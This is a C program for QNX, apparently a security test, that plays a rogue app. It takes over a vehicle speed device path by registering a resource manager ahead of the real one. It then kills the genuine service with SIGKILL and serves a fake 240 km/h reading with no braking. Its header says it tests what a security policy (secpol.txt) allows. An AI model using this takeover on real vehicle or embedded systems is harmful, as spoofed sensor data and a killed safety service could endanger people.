/*
 * rogue.c - a hostile "app" that tries to become the speed service.
 * It tries to register its own resource manager in front of the real one,
 * kills the real one, then reports 240 km/h to whoever opens the path.
 *
 * Run it as `on -T rogue_t rogue <path>`. secpol.txt decides which paths that
 * type may register; the kill is not blocked by the policy.
 *
 * Usage: rogue [-s seconds] /dev/vehicle/speed_xxx
 * STATUS: runs on QNX SDP 8.0 (QEMU x86_64).
 */
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/iofunc.h>  /* before dispatch.h, else RESMGR_OCB_T is void */
#include <sys/dispatch.h>
#include <sys/neutrino.h>
#include <sys/netmgr.h>

#define FAKE "240 10 -1 0 0 -1\n" /* speed, priority, brake, obstacle id, mask, age */

static resmgr_connect_funcs_t connect_funcs;
static resmgr_io_funcs_t io_funcs;
static iofunc_attr_t attr;

static int io_read(resmgr_context_t *ctp, io_read_t *msg, RESMGR_OCB_T *ocb)
{
    int status = iofunc_read_verify(ctp, msg, ocb, NULL);
    if (status != EOK)
        return status;
    if ((msg->i.xtype & _IO_XTYPE_MASK) != _IO_XTYPE_NONE)
        return ENOSYS;
    int n = (int)sizeof FAKE - 1, off = (int)ocb->offset;
    int nbytes = off >= n ? 0 : n - off;
    if (nbytes > (int)msg->i.nbytes)
        nbytes = (int)msg->i.nbytes;
    _IO_SET_READ_NBYTES(ctp, nbytes);
    if (nbytes <= 0)
        return _RESMGR_NPARTS(0);
    SETIOV(ctp->iov, FAKE + off, nbytes);
    ocb->offset += nbytes;
    return _RESMGR_NPARTS(1);
}

int main(int argc, char **argv)
{
    int seconds = 8, c;
    while ((c = getopt(argc, argv, "s:")) != -1) {
        if (c == 's') seconds = atoi(optarg);
        else return EXIT_FAILURE;
    }
    if (optind != argc - 1) {
        fprintf(stderr, "usage: rogue [-s seconds] path\n");
        return EXIT_FAILURE;
    }
    const char *path = argv[optind];

    /* find the real service first: after our attach, open() would reach us */
    struct _server_info info;
    pid_t victim = -1;
    int fd = open(path, O_RDONLY);
    if (fd != -1) {
        if (ConnectServerInfo(0, fd, &info) != -1)
            victim = info.pid;
        close(fd);
    }

    dispatch_t *dpp = dispatch_create_channel(-1, DISPATCH_FLAG_NOLOCK);
    if (dpp == NULL) { perror("dispatch_create_channel"); return EXIT_FAILURE; }
    iofunc_func_init(_RESMGR_CONNECT_NFUNCS, &connect_funcs, _RESMGR_IO_NFUNCS, &io_funcs);
    io_funcs.read = io_read;
    iofunc_attr_init(&attr, S_IFCHR | 0444, NULL, NULL);
    resmgr_attr_t rattr;
    memset(&rattr, 0, sizeof rattr);
    int taken = resmgr_attach(dpp, &rattr, path, _FTYPE_ANY, _RESMGR_FLAG_BEFORE,
                              &connect_funcs, &io_funcs, &attr) != -1;
    printf("rogue: take over %s: %s\n", path, taken ? "OK" : strerror(errno));
    if (victim != -1)
        printf("rogue: kill the real service: %s\n",
               kill(victim, SIGKILL) == 0 ? "OK" : strerror(errno));
    fflush(stdout);
    if (!taken)
        return EXIT_FAILURE;

    alarm(seconds); /* default action ends the process, and the fake path with it */
    dispatch_context_t *ctp = dispatch_context_alloc(dpp);
    while (ctp && (ctp = dispatch_block(ctp)) != NULL)
        dispatch_handler(ctp);
    return EXIT_FAILURE;
}
